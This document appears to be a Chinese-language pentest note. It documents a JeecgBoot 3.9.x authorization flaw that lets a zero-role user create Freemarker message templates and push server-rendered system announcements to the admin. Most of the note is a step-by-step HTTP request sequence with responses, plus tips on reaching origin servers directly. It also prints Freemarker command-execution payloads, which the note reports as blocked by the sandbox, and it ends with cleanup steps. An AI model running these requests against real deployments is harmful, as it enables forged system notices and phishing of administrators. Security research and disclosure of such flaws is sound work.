# JeecgBoot 3.9.x sysMessageTemplate BFLA → 伪造 system 公告

## 前置
- JeecgBoot 3.x / Pro 3.9.x，API 前缀从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取（常见 `/jeecgboot`，猜 `/jeecg-boot` 会命中 SPA 兜底）。
- 任意已登录 `sys_user` 的 `X-Access-Token`。**零角色也成立**（管理员刚建、`/sys/user/queryUserRole` 回 510 的号）。
- 目标常为「源站 IP + `Host: <后台域名>`」部署：直连源站，`--path-as-is`，本机系统代理必须关（`requests.Session().trust_env=False`）。串行 ≥2.9s。

## 判据（四段）
1. **权限阴性**：`GET /sys/permission/getUserPermissionByToken` 的 `allAuth` 全文不含 `messageTemplate`；`GET /sys/user/queryUserRole` → `{"code":510}`。
2. **BFLA 写**：
```http
POST /jeecgboot/sys/message/sysMessageTemplate/add
X-Access-Token: <低权 token>
Content-Type: application/json

{"templateCode":"bfla_x1","templateName":"bfla_x1","templateType":"1",
 "templateContent":"BFL=${7*7}-${'zz'?upper_case}"}
→ 200 {"code":200,"message":"添加成功！","success":true}
```
3. **触发服务端渲染 + 向任意用户投递**：
```http
POST /jeecgboot/sys/message/sysMessageTemplate/sendMsg
X-Access-Token: <低权 token>
Content-Type: application/json

{"msgType":"system","receiver":"admin","templateCode":"bfla_x1","testData":"{\"k\":\"v\"}"}
→ 200 {"code":200,"message":"消息发送成功！","success":true}
```
4. **落库实证**（换 admin token）：
```http
GET /jeecgboot/sys/annountCement/list?pageNo=1&pageSize=1&column=createTime&order=desc
X-Access-Token: <admin token>
→ result.records[0] = {"id":"...","titile":"消息发送测试","msgContent":"BFL=49-ZZ","sender":null}
```
`msgContent` 出现 49 / ZZ 即服务端 Freemarker **真实求值**；`sender=null` 在业务上即 system 身份。公告出现在 admin 的站内消息里，构成可复用的「伪造系统公告 / 站内钓鱼」通道。

## 阴性对照与边界（很重要，别误报 RCE）
- `POST /sys/api/parseTemplateByCode` 对同一模板返回**原文**，因为它只做 `${key}` 字面 replace（`SysBaseApiImpl.java:713-731`），不能用来证明求值。
- `command execution validation` 未取得：
  - `${"freemarker.template.utility.Execute"?new()("id")}` → `Instantiating freemarker.template.utility.Execute is not allowed in the template for security reasons.`
  - `${"freemarker.ext.beans.BeansWrapper"?new()}` → `Class ... does not implement freemarker.template.TemplateModel`
  - `getClassLoader` → null / 成员访问策略拦截
  → 结论：SAFER_RESOLVER 沙箱内的模板注入原语，不构成命令执行。

## 清理
```http
GET    /sys/message/sysMessageTemplate/list?templateCode=bfla_x1   # 取 id
DELETE /sys/message/sysMessageTemplate/delete?id=<id>
DELETE /sys/annountCement/delete?id=<公告 id>
DELETE /sys/user/delete?id=<测试零角色号 id>
```
均回 200，回读模板列表为空、用户 total=0 才算清干净。

## 脚本
见同条目落盘 `bfla_messagetemplate.py`。
